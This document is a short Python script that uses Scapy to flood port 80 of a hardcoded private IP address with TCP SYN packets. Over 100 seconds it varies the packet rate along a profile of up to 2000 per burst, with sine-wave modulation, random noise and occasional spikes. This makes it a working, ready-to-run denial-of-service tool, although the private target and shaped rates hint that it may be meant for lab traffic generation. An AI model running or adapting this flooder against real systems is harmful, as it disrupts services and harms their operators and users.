from scapy.all import *
import random
import time
import math

random.seed(43)

# shouldnt use config file
TARGET_IP = "192.168.100.109"
TARGET_PORT = 80
INTERVAL = 5
TOTAL_DURATION = 100
END = 100

profile = [
    100,
    300,
    800,
    2000,
    1000,
    500,
]

start_time = time.time()

while time.time() - start_time < TOTAL_DURATION:

    elapsed = time.time() - start_time

    idx = int(elapsed // INTERVAL) % len(profile)
    next_idx = (idx + 1) % len(profile)

    progress = (elapsed % INTERVAL) / INTERVAL

    base_rate = (
        profile[idx] * (1 - progress)
        + profile[next_idx] * progress
    )

    micro_wave = 0.2 * math.sin(2 * math.pi * elapsed / 5)
    noise = random.uniform(-0.15, 0.15)

    rate = base_rate * (1 + micro_wave + noise)

    if random.random() < 0.03:
        rate *= random.uniform(2, 5)

    rate = max(1, int(rate))

    pkt = (
        IP(dst = TARGET_IP)
        / TCP(
            sport = RandShort(),
            dport = TARGET_PORT,
            flags = "S"
        )
    )

    send(pkt, count = rate, verbose = False)

    # print(
    #     f"{elapsed:6.1f}s | "
    #     f"phase={idx} -> {next_idx} | "
    #     f"pps={rate}"
    # )

    time.sleep(1)